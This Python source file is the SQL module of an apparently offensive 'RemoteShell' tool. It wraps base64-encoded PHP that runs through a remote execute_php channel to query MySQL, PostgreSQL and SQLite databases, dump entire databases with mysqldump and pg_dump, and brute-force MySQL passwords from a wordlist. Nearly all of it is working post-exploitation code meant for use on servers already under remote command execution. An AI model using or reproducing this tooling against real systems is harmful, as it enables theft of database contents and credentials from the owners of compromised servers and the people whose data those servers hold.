"""SQL operations module for RemoteShell."""

import base64
from typing import Dict, List, Optional

from .base import BaseModule


class SQLModule(BaseModule):
    """Module for SQL database operations."""

    def mysql_query(
        self,
        query: str,
        host: str = "localhost",
        user: str = "root",
        password: str = "",
        database: str = "",
    ) -> str:
        """Execute MySQL query.

        Args:
            query: SQL query to execute
            host: Database host
            user: Database user
            password: Database password
            database: Database name

        Returns:
            Query result
        """
        encoded_query = base64.b64encode(query.encode()).decode()

        php_code = f"""
        $query = base64_decode('{encoded_query}');
        $conn = mysqli_connect('{host}', '{user}', '{password}', '{database}');
        if (!$conn) {{
            echo 'CONNECTION_FAILED: ' . mysqli_connect_error();
            exit;
        }}
        $result = mysqli_query($conn, $query);
        if ($result === false) {{
            echo 'QUERY_FAILED: ' . mysqli_error($conn);
        }} else if ($result === true) {{
            echo 'QUERY_SUCCESS';
        }} else {{
            while ($row = mysqli_fetch_assoc($result)) {{
                echo json_encode($row) . "\\n";
            }}
        }}
        mysqli_close($conn);
        """

        return self.execute_php(php_code)

    def postgres_query(
        self,
        query: str,
        host: str = "localhost",
        user: str = "postgres",
        password: str = "",
        database: str = "postgres",
        port: int = 5432,
    ) -> str:
        """Execute PostgreSQL query.

        Args:
            query: SQL query to execute
            host: Database host
            user: Database user
            password: Database password
            database: Database name
            port: Database port

        Returns:
            Query result
        """
        encoded_query = base64.b64encode(query.encode()).decode()

        php_code = f"""
        $query = base64_decode('{encoded_query}');
        $conn_string = "host={host} port={port} dbname={database} user={user} password={password}";
        $conn = pg_connect($conn_string);
        if (!$conn) {{
            echo 'CONNECTION_FAILED';
            exit;
        }}
        $result = pg_query($conn, $query);
        if (!$result) {{
            echo 'QUERY_FAILED: ' . pg_last_error($conn);
        }} else {{
            while ($row = pg_fetch_assoc($result)) {{
                echo json_encode($row) . "\\n";
            }}
        }}
        pg_close($conn);
        """

        return self.execute_php(php_code)

    def sqlite_query(self, query: str, database: str) -> str:
        """Execute SQLite query.

        Args:
            query: SQL query to execute
            database: Database file path

        Returns:
            Query result
        """
        encoded_query = base64.b64encode(query.encode()).decode()

        php_code = f"""
        $query = base64_decode('{encoded_query}');
        $db = new SQLite3('{database}');
        if (!$db) {{
            echo 'CONNECTION_FAILED';
            exit;
        }}
        $result = $db->query($query);
        if (!$result) {{
            echo 'QUERY_FAILED: ' . $db->lastErrorMsg();
        }} else {{
            while ($row = $result->fetchArray(SQLITE3_ASSOC)) {{
                echo json_encode($row) . "\\n";
            }}
        }}
        $db->close();
        """

        return self.execute_php(php_code)

    def mysql_dump(
        self,
        host: str = "localhost",
        user: str = "root",
        password: str = "",
        database: str = "",
        output_file: Optional[str] = None,
    ) -> str:
        """Dump MySQL database.

        Args:
            host: Database host
            user: Database user
            password: Database password
            database: Database name
            output_file: Output file path (if None, outputs to stdout)

        Returns:
            Dump output or confirmation message
        """
        cmd = f"mysqldump -h {host} -u {user}"
        if password:
            cmd += f" -p'{password}'"
        if database:
            cmd += f" {database}"
        else:
            cmd += " --all-databases"

        if output_file:
            cmd += f" > '{output_file}'"

        return self.execute(cmd)

    def postgres_dump(
        self,
        host: str = "localhost",
        user: str = "postgres",
        database: str = "postgres",
        output_file: Optional[str] = None,
    ) -> str:
        """Dump PostgreSQL database.

        Args:
            host: Database host
            user: Database user
            database: Database name
            output_file: Output file path

        Returns:
            Dump output or confirmation message
        """
        cmd = f"pg_dump -h {host} -U {user} {database}"
        if output_file:
            cmd += f" > '{output_file}'"

        return self.execute(cmd)

    def bruteforce_mysql(self, host: str, user: str, wordlist_path: str) -> List[str]:
        """Brute force MySQL password.

        Args:
            host: Database host
            user: Username to test
            wordlist_path: Path to password wordlist file

        Returns:
            List of valid passwords found
        """
        # Read wordlist
        php_code = f"""
        $passwords = file('{wordlist_path}', FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        $valid = array();
        foreach ($passwords as $pass) {{
            @$conn = mysqli_connect('{host}', '{user}', $pass);
            if ($conn) {{
                $valid[] = $pass;
                mysqli_close($conn);
            }}
        }}
        echo json_encode($valid);
        """

        result = self.execute_php(php_code)
        try:
            import json

            return json.loads(result)
        except:
            return []

    def list_mysql_databases(
        self, host: str = "localhost", user: str = "root", password: str = ""
    ) -> List[str]:
        """List all MySQL databases.

        Args:
            host: Database host
            user: Database user
            password: Database password

        Returns:
            List of database names
        """
        result = self.mysql_query("SHOW DATABASES", host, user, password)
        databases = []
        for line in result.strip().split("\n"):
            if line and not line.startswith("CONNECTION_") and not line.startswith("QUERY_"):
                try:
                    import json

                    data = json.loads(line)
                    databases.append(data.get("Database", ""))
                except:
                    pass
        return databases

    def list_mysql_tables(self, host: str, user: str, password: str, database: str) -> List[str]:
        """List all tables in MySQL database.

        Args:
            host: Database host
            user: Database user
            password: Database password
            database: Database name

        Returns:
            List of table names
        """
        result = self.mysql_query(f"SHOW TABLES", host, user, password, database)
        tables = []
        for line in result.strip().split("\n"):
            if line and not line.startswith("CONNECTION_") and not line.startswith("QUERY_"):
                try:
                    import json

                    data = json.loads(line)
                    # Get first value from dict (table name)
                    tables.append(list(data.values())[0])
                except:
                    pass
        return tables
